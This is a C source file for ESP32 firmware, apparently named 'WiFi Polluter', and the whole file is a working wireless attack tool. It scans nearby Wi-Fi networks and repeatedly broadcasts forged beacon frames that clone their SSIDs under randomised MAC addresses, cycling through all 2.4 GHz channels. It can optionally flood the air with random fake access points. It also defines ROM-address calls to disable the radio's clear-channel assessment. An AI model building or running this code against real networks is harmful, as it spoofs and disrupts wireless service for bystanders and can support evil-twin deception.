#include <stdint.h>
#include <stdio.h>
#include <stdbool.h>
#include <stdlib.h>
#include <limits.h>
#include <string.h>

#include "esp_err.h"
#include "esp_random.h"
#include "esp_private/wifi_types.h"
#include "esp_wifi.h"
#include "esp_wifi_types_generic.h"
#include "freertos/idf_additions.h"
#include "freertos/projdefs.h"
#include "nvs_flash.h"
#include "portmacro.h"
#include "sdkconfig.h"
#include "freertos/FreeRTOS.h"
#include "freertos/task.h"
#include "esp_chip_info.h"
#include "esp_flash.h"
#include "esp_system.h"

#include "repl_console.h"
#include "shared_defines.h"
#include "beacon_frame.h"

#define ROM_PHY_DISABLE_CCA_ADDRESS 0x40005e74
#define ROM_PHY_ENABLE_CCA_ADDRESS 0x40005e80

#define POLLUTER_PINNED_CORE 1
#define MAX_2_4_GHZ_WIFI_CHANNELS 13

bool run_wifi_polluter = false;
uint32_t wifi_scan_interval_ms = 60000;
uint32_t mac_address_change_interval_ms = 5000;
uint16_t wifi_max_records = 32;
uint8_t spam_count_per_station = 16;
bool print_spam = false;
bool create_fake_aps = false;

SemaphoreHandle_t run_wifi_polluter_mutex;

static bool should_polluter_run(bool *changed) __attribute__((nonnull(1)));

void enable_cca(void){ ((void(*)(void))ROM_PHY_ENABLE_CCA_ADDRESS)(); }
void disable_cca(void){ ((void(*)(void))ROM_PHY_DISABLE_CCA_ADDRESS)(); }

bool is_polluter_running(void){
    xSemaphoreTake(run_wifi_polluter_mutex, portMAX_DELAY);
    bool ret = run_wifi_polluter;
    xSemaphoreGive(run_wifi_polluter_mutex);
    return ret;
}

void set_polluter_running_state(bool run){
    xSemaphoreTake(run_wifi_polluter_mutex, portMAX_DELAY);
    run_wifi_polluter = run;
    xSemaphoreGive(run_wifi_polluter_mutex);
}

static bool should_polluter_run(bool *changed){ 
    static bool last = false;
    return last != is_polluter_running() ? (*changed = true, last = !last) : (*changed = false, last); 
}

int next_channel(void){
    static int current_channel = 1;
    return ++current_channel > MAX_2_4_GHZ_WIFI_CHANNELS ? (current_channel = 1) : current_channel;
}

static void init_wifi_sta(void){
    esp_err_t ret = nvs_flash_init();
    if (ret == ESP_ERR_NVS_NO_FREE_PAGES || ret == ESP_ERR_NVS_NEW_VERSION_FOUND) {
        ESP_ERROR_CHECK(nvs_flash_erase());
        ret = nvs_flash_init();
    }
    ESP_ERROR_CHECK(ret);

    ESP_ERROR_CHECK(esp_netif_init());
    ESP_ERROR_CHECK(esp_event_loop_create_default());
    esp_netif_t *sta_netif = esp_netif_create_default_wifi_sta();
    assert(sta_netif);

    wifi_init_config_t init_config = WIFI_INIT_CONFIG_DEFAULT();
    ESP_ERROR_CHECK(esp_wifi_init(&init_config));
    ESP_ERROR_CHECK(esp_wifi_set_mode(WIFI_MODE_STA));
    ESP_ERROR_CHECK(esp_wifi_start());
}

static void randomize_mac_inplace(uint8_t* mac){
    for(int i = 0; i < MAC_ADDR_SIZE; i++) mac[i] = (uint8_t)(esp_random() % UINT8_MAX);
}

static void randomize_ssid_inplace(uint8_t *ssid){
    for(int i = 0; i < MAX_SSID_LEN; i++) ssid[i] = (uint8_t)'a' + (esp_random() % 26);
    ssid[MAX_SSID_LEN] = '\0';
}

static void pollute(uint8_t *mac_addr, wifi_beacon_t *beacon, uint8_t *ssid, uint8_t *beacon_frame_buffer, size_t ssid_length, uint8_t channel, bool locked){
    populate_beacon(beacon, ssid, (uint8_t)ssid_length, mac_addr, channel, locked);
    uint8_t frame_length = generate_beacon_frame(beacon_frame_buffer, beacon);

    esp_err_t err = esp_wifi_80211_tx(WIFI_IF_STA, beacon_frame_buffer, frame_length, true);
    if(print_spam) printf("%.*s|%02x:%02x:%02x:%02x:%02x:%02x\n", (int)ssid_length, ssid, mac_addr[0], mac_addr[1], mac_addr[2], mac_addr[3], mac_addr[4], mac_addr[5]);
    if(err != ESP_OK && err != ESP_ERR_NO_MEM) printf("tx failed: %s\n", esp_err_to_name(err));
    if(err == ESP_ERR_NO_MEM) vTaskDelay(pdMS_TO_TICKS(20));
    vTaskDelay(pdMS_TO_TICKS(2));
}

static void wifi_polluter_task(void* args){
    (void)args;

    bool changed_running_state = false;
    bool run = false;

    TickType_t last_scan = 0;
    TickType_t scan_interval = pdMS_TO_TICKS(wifi_scan_interval_ms);

    TickType_t last_mac_change = 0;
    TickType_t mac_addr_change_interval = pdMS_TO_TICKS(mac_address_change_interval_ms);

    wifi_scan_config_t scan_config = {0};
    ESP_ERROR_CHECK(esp_wifi_scan_start(&scan_config, true));

    wifi_ap_record_t records[wifi_max_records];
    uint16_t found_ap_count = 0;
    int max_found_ap_dif = 0;

    uint8_t mac_addr[MAC_ADDR_SIZE];
    int channel = 1;

    wifi_beacon_t beacon = {0};
    uint8_t beacon_frame_buffer[MAX_WIFI_BEACON_SIZE];

    while(true){
        run = should_polluter_run(&changed_running_state);
        if(run && changed_running_state){
            printf("Polluter started...\n");
        }
        else if(!run && changed_running_state){
            printf("Polluter stopped...\n");
        }

        changed_running_state = false;

        if(!run){
            vTaskDelay(pdMS_TO_TICKS(100));
            continue;
        }
        
        TickType_t now = xTaskGetTickCount();

        if (last_scan == 0 || now - last_scan >= scan_interval) {
            ESP_ERROR_CHECK(esp_wifi_scan_start(&scan_config, true));
            ESP_ERROR_CHECK(esp_wifi_scan_get_ap_num(&found_ap_count));
            uint16_t record_count = wifi_max_records;
            ESP_ERROR_CHECK(esp_wifi_scan_get_ap_records(&record_count, records));
            found_ap_count = record_count;

            last_scan = now;
        }

        if(last_mac_change == 0 || now - last_mac_change >= mac_addr_change_interval){
            mac_addr_change_interval = pdMS_TO_TICKS(mac_address_change_interval_ms);
            randomize_mac_inplace(mac_addr);
            last_mac_change = now;
        }

        ESP_ERROR_CHECK(esp_wifi_set_channel(channel, WIFI_SECOND_CHAN_NONE));

        max_found_ap_dif = wifi_max_records - found_ap_count;

        if(create_fake_aps && max_found_ap_dif > 0){
            for(int i = 0; i < max_found_ap_dif; i++){
                uint8_t random_ssid[MAX_SSID_LEN + 1];
                randomize_ssid_inplace(random_ssid);
                pollute(mac_addr, &beacon, random_ssid, beacon_frame_buffer, MAX_SSID_LEN + 1, channel, true);
            }
        }
            
        uint16_t ap_count = found_ap_count > wifi_max_records ? wifi_max_records : found_ap_count;
        for(uint16_t ap_idx = 0; ap_idx < ap_count; ap_idx++){
            wifi_ap_record_t *cur = records + ap_idx;
            size_t ssid_length = strnlen((const char*)cur->ssid, sizeof cur->ssid);

            for(int i = 0; i < spam_count_per_station; i++){
                bool locked = cur->authmode != WIFI_AUTH_OPEN;
                pollute(mac_addr, &beacon, cur->ssid, beacon_frame_buffer, ssid_length, channel, locked);
            }
        }

        channel = next_channel();
        vTaskDelay(pdMS_TO_TICKS(2));
    }
}

void app_main(void){
    run_wifi_polluter_mutex = xSemaphoreCreateMutex();

    init_wifi_sta();

    TaskHandle_t polluter_handle;
    xTaskCreatePinnedToCore(wifi_polluter_task, "WiFi Polluter", 8196, NULL, 2, &polluter_handle, POLLUTER_PINNED_CORE);
    
    start_console();
}
